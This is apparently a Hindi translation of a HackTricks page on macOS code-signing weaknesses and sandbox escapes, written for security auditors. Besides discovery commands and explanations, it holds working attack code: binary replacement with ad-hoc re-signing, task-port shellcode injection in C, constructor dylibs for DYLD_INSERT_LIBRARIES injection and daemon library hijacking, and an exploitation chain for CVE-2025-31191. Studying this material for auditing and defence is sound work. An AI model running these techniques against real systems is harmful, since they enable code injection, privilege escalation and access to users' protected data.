# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>macOS कोड साइनिंग की कमज़ोरियाँ और सैंडबॉक्स से बच निकलना

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>एड-हॉक हस्ताक्षरित बाइनरीज़

### <span class="translation-source-anchor" id="basic-information"></span>मूल जानकारी

**एड-हॉक साइनिंग** (`CS_ADHOC`) एक ऐसा कोड हस्ताक्षर बनाती है जिसमें **कोई प्रमाणपत्र श्रृंखला नहीं** होती। यह फिर भी हस्ताक्षरित कोड का हैश बनाती है, इसलिए सत्यापन से बदलाव का पता चल सकता है, लेकिन यह ऐसी कोई डेवलपर पहचान नहीं देती जिसे कोई अन्य घटक प्रमाणित कर सके। एक्ज़ीक्यूटेबल को बदलकर फिर से हस्ताक्षरित करने पर एक अलग CodeDirectory/CDHash बनता है।<sup>[[1]](#references)[[4]](#references)</sup>

Apple Silicon वाले Mac पर, सभी एक्ज़ीक्यूटेबल के लिए कम-से-कम एड-हॉक हस्ताक्षर आवश्यक है। इसका अर्थ है कि आपको कई डेवलपमेंट टूल, Homebrew पैकेज और तृतीय-पक्ष यूटिलिटी में एड-हॉक हस्ताक्षर मिलेंगे।

### <span class="translation-source-anchor" id="why-this-matters"></span>यह क्यों महत्वपूर्ण है

- **सत्यापित की जा सकने वाली हस्ताक्षरकर्ता पहचान नहीं** — केवल पथ, एड-हॉक स्थिति या बिना पिन किए गए पहचानकर्ता को स्वीकार करने वाली जाँच यह स्थापित नहीं कर सकती कि बाइनरी किसने बनाई।
- **विशेषाधिकार-युक्त स्थानों** (FDA, डेमन, हेल्पर) में मौजूद तृतीय-पक्ष एड-हॉक बाइनरी उच्च-प्राथमिकता वाले लक्ष्य हैं, यदि उनकी फ़ाइल या मूल डायरेक्टरी लिखने योग्य हो।
- CDHash, designated-requirement या requirement-backed TCC जाँच **बदलाव का पता लगाती है**। पथ-आधारित नीति शायद ऐसा न करे; वास्तविक requirement की जाँच करें और दोबारा परीक्षण करके अनुमति की पुष्टि करें—यह न मानें कि री-साइनिंग के बाद भी अनुमति बनी रहती है।

### <span class="translation-source-anchor" id="discovery"></span>खोज

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>हमला: बाइनरी बदलना

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>डीबग किए जा सकने वाली प्रक्रियाएँ (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>मूल जानकारी

**`com.apple.security.get-task-allow`** एंटाइटलमेंट (या `CS_GET_TASK_ALLOW` फ़्लैग) अधिकृत डीबगर को प्रक्रिया का task port प्राप्त करने देता है, भले ही Hardened Runtime आम तौर पर ऐसा होने से रोकता हो। सफल डीबगर मेमोरी पढ़ सकता है, रजिस्टर बदल सकता है, कोड इंजेक्ट कर सकता है और निष्पादन को नियंत्रित कर सकता है।<sup>[[3]](#references)</sup>

यह सुविधा **केवल डेवलपमेंट बिल्ड के लिए** है। फिर भी, कुछ तृतीय-पक्ष बाइनरी इस एंटाइटलमेंट के साथ प्रोडक्शन में भेजी जाती हैं।

> [!CAUTION]
> प्रोडक्शन बाइनरी में `get-task-allow` होना शोषण के लिए एक शक्तिशाली साधन है। `taskgated`, कॉलर की पहचान, सैंडबॉक्सिंग, डीबगर एंटाइटलमेंट और Developer Tools प्राधिकरण अब भी यह निर्धारित करते हैं कि कोई खास क्लाइंट task port प्राप्त कर सकता है या नहीं; `lldb`/`debugserver` और इच्छित इंजेक्टर—दोनों के साथ परीक्षण करें। अटैचमेंट सफल होने पर, इंजेक्ट किया गया कोड लक्ष्य के एंटाइटलमेंट, TCC अनुमतियों और सुरक्षा संदर्भ के साथ चलता है।

### <span class="translation-source-anchor" id="discovery-1"></span>खोज

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>हमला: Task Port के ज़रिए कोड इंजेक्शन

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>लाइब्रेरी वैलिडेशन नहीं और DYLD एनवायरनमेंट

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>रनटाइम लाइब्रेरी-वैलिडेशन हटाना

निजी एंटाइटलमेंट **`com.apple.private.security.clear-library-validation`** प्रोसेस लॉन्च के समय लाइब्रेरी वैलिडेशन को बंद नहीं करता। इसके बजाय, यह प्रोसेस को रनटाइम पर स्वयं `csops(..., CS_OPS_CLEAR_LV, ...)` कॉल करने की अनुमति देता है। इसके बाद XNU `CS_REQUIRE_LV | CS_FORCED_LV` को हटाता है, बशर्ते कॉलर के पास एंटाइटलमेंट हो और वह हैंडलर की अतिरिक्त जाँचों को पूरा करे। नतीजतन, कोई प्रोसेस लाइब्रेरी वैलिडेशन हटाने वाले कोड पाथ तक पहुँचने के बाद ही लाइब्रेरी-इंजेक्शन का व्यवहार्य लक्ष्य बन सकता है।<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>घातक संयोजन

जब किसी बाइनरी में **दोनों** हों:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (कोई भी dylib लोड करता है)
- `com.apple.security.cs.allow-dyld-environment-variables` (DYLD env vars स्वीकार करता है)

यह कोड-इंजेक्शन का एक बेहद मूल्यवान संयोजन है, क्योंकि Hardened Runtime अविश्वसनीय लाइब्रेरी और DYLD पर्यावरण वैरिएबल—दोनों की अनुमति देता है। लॉन्च संदर्भ फिर भी DYLD वैरिएबल हटाने में सक्षम हो सकता है (उदाहरण के लिए, संरक्षित या विशेषाधिकार-प्राप्त निष्पादन पाथ में), इसलिए एंटाइटलमेंट की इस जोड़ी को बिना शर्त मानने के बजाय सटीक इनवोकेशन की पुष्टि करें।

### <span class="translation-source-anchor" id="discovery-2"></span>खोज

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>हमला: DYLD_INSERT_LIBRARIES इंजेक्शन

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>सैंडबॉक्स के अस्थायी अपवाद

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>ये सैंडबॉक्स को कैसे कमज़ोर करते हैं

सैंडबॉक्स के अस्थायी अपवाद (`com.apple.security.temporary-exception.*`) App Sandbox में छेद कर देते हैं:<sup>[[2]](#references)</sup>

| अपवाद | इससे क्या अनुमति मिलती है |
|---|---|
| `temporary-exception.mach-lookup.global-name` | सिस्टम-व्यापी XPC/Mach सेवाओं से कनेक्ट करें |
| `temporary-exception.files.absolute-path.read-write` | ऐप कंटेनर के बाहर की फ़ाइलें पढ़ें/लिखें |
| `temporary-exception.iokit-user-client-class` | IOKit यूज़र-क्लाइंट कनेक्शन खोलें |
| `temporary-exception.shared-preference.read-only` | अन्य ऐप्स की प्राथमिकताएँ पढ़ें |
| `temporary-exception.files.home-relative-path.read-write` | `~` के सापेक्ष पाथ तक पहुँचें |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Mach-Lookup अपवाद = सैंडबॉक्स से बच निकलने का साधन

सबसे खतरनाक अपवाद **mach-lookup** है — यह सैंडबॉक्स किए गए ऐप को विशेषाधिकार-प्राप्त डेमॉन से बात करने देता है:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>हमला: Mach-Lookup के ज़रिए सैंडबॉक्स से बच निकलना

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>कोड-साइनिंग जाँचें XPC क्लाइंट की अखंडता साबित नहीं करतीं

कोई XPC सेवा अपने ऑडिट टोकन से कोड-साइनिंग की स्थिति निकालकर और Apple के **प्लैटफ़ॉर्म बाइनरी** या `CS_REQUIRE_LV`/`CS_FORCED_LV` वाला क्लाइंट स्वीकार करके कनेक्शन को प्रमाणित कर सकती है। ये जाँचें निष्पादन योग्य फ़ाइल और चुने गए प्रक्रिया फ़्लैग का वर्णन करती हैं; वे यह साबित नहीं करतीं कि मौजूदा एड्रेस स्पेस में केवल विश्वसनीय कोड ही मौजूद है। ImageCapture सेवाओं पर शोध से पता चला कि इंजेक्शन के लिए उपयुक्त Apple बाइनरी, जैसे `/bin/ls`, `DYLD_INSERT_LIBRARIES` के ज़रिए हमलावर की dylib लोड कर सकती है और फिर प्लैटफ़ॉर्म क्लाइंट के रूप में कनेक्ट हो सकती है। लाइब्रेरी-वैलिडेशन फ़्लैग की बाद की जाँच को भी दरकिनार कर दिया गया था। इसके बाद Apple ने macOS 15 में सेवा को अपना निजी प्राधिकरण एंटाइटलमेंट अनिवार्य करने के लिए बदल दिया।<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>आक्रामक ऑडिट कार्यप्रवाह

1. `listener:shouldAcceptNewConnection:` (या समकक्ष निम्न-स्तरीय XPC हैंडलर) को रिवर्स करें और उन निर्णयों की पहचान करें जो केवल `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` या `CS_FORCED_LV` पर आधारित हैं।
2. प्रोटोकॉल के साथ संवाद कर सकने वाले Apple-साइन किए गए क्लाइंट की सूची बनाएँ, फिर Hardened Runtime और एंटाइटलमेंट की जाँच करें। केवल प्लैटफ़ॉर्म हस्ताक्षर इस बात का प्रमाण नहीं है कि DYLD इंजेक्शन रोका गया है।
3. उम्मीदवार को **लक्ष्य macOS बिल्ड** पर परखें। अगर कोई constructor dylib लोड होती है, तो उसी constructor से सेवा का कनेक्शन बनाएँ, ताकि ऑडिट टोकन स्वीकृत प्लैटफ़ॉर्म प्रक्रिया का हो।
4. विक्रेता के हर पैच को दोबारा परखें: उसी प्राधिकरण निर्णय में एक और परिवर्तनशील प्रक्रिया-स्थिति फ़्लैग जोड़ने से शायद confused-deputy की मूल कमजोरी दूर न हो।

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> macOS के अलग-अलग रिलीज़ में DYLD का व्यवहार, AMFI नीति और सेवा-पक्ष की जाँचें बदलती रहती हैं। पूरी तरह पैच किए गए होस्ट पर विफलता से यह साबित नहीं होता कि वही हमला कमज़ोर रिलीज़ पर भी विफल हुआ था।

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>सुरक्षा-सीमित बुकमार्क की जालसाज़ी (CVE-2025-31191)

सुरक्षा-सीमित बुकमार्क, उपयोगकर्ता द्वारा चुनी गई फ़ाइल को अगले लॉन्च तक उपलब्ध रखते हैं। सैंडबॉक्स एक्सटेंशन बूट तक ही मान्य होता है, इसलिए `ScopedBookmarkAgent` इसकी पुष्टि करके लंबे समय तक मान्य HMAC-प्रमाणित बुकमार्क बनाता है; जब ऐप बाद में वह बुकमार्क प्रस्तुत करता है, तो एजेंट उसकी पुष्टि करके नया सैंडबॉक्स एक्सटेंशन जारी करता है। साइनिंग सीक्रेट लॉगिन कीचेन में संग्रहित होता है और बंडल आइडेंटिफ़ायर का उपयोग करके हर ऐप के लिए एक अलग कुंजी निकाली जाती है।<sup>[[7]](#references)</sup>

प्रभावित सिस्टम में, कीचेन ACL किसी अविश्वसनीय प्रक्रिया को `com.apple.scopedbookmarksagent.xpc` सीक्रेट **पढ़ने** से तो रोकता था, लेकिन उसे हटाने से नहीं। कम्प्रोमाइज़ किया गया सैंडबॉक्स ऐप उस आइटम को ज्ञात सीक्रेट और हमलावर-नियंत्रित ACL से बदल सकता था, ऐप-विशिष्ट HMAC कुंजी निकाल सकता था, लिखने योग्य कंटेनर की बुकमार्क plist में एंट्रियाँ जाली बना सकता था और `ScopedBookmarkAgent` से उन्हें फ़ाइल-एक्सेस एक्सटेंशन में बदलने को कह सकता था। इससे सुरक्षा-सीमित बुकमार्क इस्तेमाल करने वाला कोई भी सैंडबॉक्स ऐप, फ़ाइल-पिकर से दोबारा चयन कराए बिना, मनमानी फ़ाइलों तक पहुँच देने वाले सैंडबॉक्स से बच निकलने का संभावित ज़रिया बन गया। Apple ने 31 मार्च, 2025 के सुरक्षा अपडेट में इस समस्या को ठीक किया।<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>प्रारंभिक जाँच और हमले की कड़ी

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

कमज़ोर होस्ट पर शोषण की प्रक्रिया यह है:

1. ऐसे सैंडबॉक्स ऐप के भीतर कोड निष्पादन हासिल करें जो स्थायी सुरक्षा-सीमित बुकमार्क इस्तेमाल करता हो।
2. एजेंट के कीचेन साइनिंग आइटम को किसी ज्ञात सीक्रेट और अनुमतिपूर्ण ACL से बदलें।
3. `HMAC-SHA256(key=known_secret, data=bundle_id)` की गणना करें और ऐप के लिखने योग्य बुकमार्क स्टोर में किसी उपयोगी पथ के लिए जाली बुकमार्क बनाएँ।
4. ऐप्लिकेशन के सामान्य बुकमार्क-समाधान पथ को ट्रिगर करें, ताकि `ScopedBookmarkAgent` सैंडबॉक्स एक्सटेंशन लौटाए।
5. नई फ़ाइल पहुँच का उपयोग करके, उस उपयोगकर्ता के लिए उपलब्ध सैंडबॉक्स से बाहर के किसी निष्पादन या डेटा लक्ष्य को ओवरराइट करें।

यह **पैच किए गए संस्करण की तकनीक** है: इसका उपयोग ट्रस्ट सीमा को समझने और बिना पैच वाले सिस्टम का आकलन करने के लिए करें, न कि वर्तमान रिलीज़ के बारे में कोई धारणा बनाने के लिए। मौजूदा परीक्षण के लिए, बुकमार्क पार्सिंग, पहचान बाइंडिंग, कीचेन आइटम के जीवनचक्र और एजेंट के आसपास कन्फ्यूज़्ड-डिप्टी व्यवहार पर ध्यान दें।

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Apple के निजी एंटाइटलमेंट

### <span class="translation-source-anchor" id="what-they-are"></span>वे क्या हैं

`com.apple.private.*` से शुरू होने वाले एंटाइटलमेंट निजी क्षमताओं की पहचान करते हैं। **यह न मानें कि एंटरप्राइज़ साइनिंग, MDM या App Store के बाहर वितरण उन्हें अधिकृत करता है।** macOS पर, प्रतिबंधित एंटाइटलमेंट के लिए प्रोविज़निंग प्रोफ़ाइल में प्राधिकरण आवश्यक है; कुछ सार्वजनिक App Sandbox और Hardened Runtime एंटाइटलमेंट पर कोई प्रतिबंध नहीं है। `codesign` द्वारा दिखाई गई कुंजी केवल एक दावा है, इस बात का प्रमाण नहीं कि प्रोविज़निंग उसे अधिकृत करती है या कोई संरक्षित कार्रवाई सफल होगी।<sup>[[8]](#references)</sup>

क्षमता-विशिष्ट पूर्वापेक्षाओं और डिबगर-साइड तथा टार्गेट-साइड एंटाइटलमेंट के बीच अंतर के लिए [खतरनाक एंटाइटलमेंट कैटलॉग](macos-dangerous-entitlements.md) देखें।

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>खतरनाक निजी एंटाइटलमेंट

| एंटाइटलमेंट | क्षमता |
|---|---|
| `com.apple.private.tcc.manager` | TCC डेटाबेस को पूरी तरह पढ़ना/लिखना |
| `com.apple.private.tcc.allow` | निर्दिष्ट TCC सेवाओं तक पहुँच |
| `com.apple.private.security.no-sandbox` | सैंडबॉक्स के बिना चलाना |
| `com.apple.private.iokit` | IOKit ड्राइवर तक सीधी पहुँच |
| `com.apple.private.kernel.\*` | कर्नेल इंटरफ़ेस तक पहुँच |
| `com.apple.private.xpc.launchd.job-label` | launchd जॉब पंजीकृत/प्रबंधित करना |
| `com.apple.rootless.install` | SIP-सुरक्षित पथों पर लिखना |

### <span class="translation-source-anchor" id="discovery-3"></span>खोज

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>कस्टम सैंडबॉक्स प्रोफ़ाइल (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>वे क्या हैं

बाइनरी SBPL (Seatbelt Profile Language) में लिखी गई **कस्टम सैंडबॉक्स प्रोफ़ाइलों** के साथ वितरित हो सकते हैं। ये प्रोफ़ाइल डिफ़ॉल्ट App Sandbox से अधिक प्रतिबंधात्मक या **अधिक अनुमतिपूर्ण** हो सकती हैं।

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>कस्टम प्रोफ़ाइलों का ऑडिट

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>लिखने योग्य लाइब्रेरी पथ

### <span class="translation-source-anchor" id="what-they-are-2"></span>वे क्या हैं

जब कोई बाइनरी किसी ऐसे पथ से डायनेमिक लाइब्रेरी लोड करती है, जिस पर मौजूदा उपयोगकर्ता **लिख सकता है**, तो उस लाइब्रेरी को दुर्भावनापूर्ण कोड से बदला जा सकता है।

### <span class="translation-source-anchor" id="discovery-4"></span>खोज

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>हमला: Dylib प्रतिस्थापन

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Apple Developer — कोड साइनिंग गाइड](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — ऐप सैंडबॉक्स](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — एंटाइटलमेंट](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (`CS_OPS_*` ऑपरेशन और `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (`csops` / `CS_OPS_CLEAR_LV` हैंडलर)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [macOS सैंडबॉक्स से बच निकलने का नया युग: एक अनदेखे हमले के क्षेत्र में गहराई से पड़ताल और 10 से अधिक नई कमज़ोरियों का पता लगाना](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [CVE-2025-31191 का विश्लेषण: macOS में सुरक्षा-स्कोप वाले बुकमार्क पर आधारित सैंडबॉक्स से बच निकलना](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple डेवलपर — TN3125: कोड साइनिंग के अंदर: प्रोविज़निंग प्रोफ़ाइलें](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
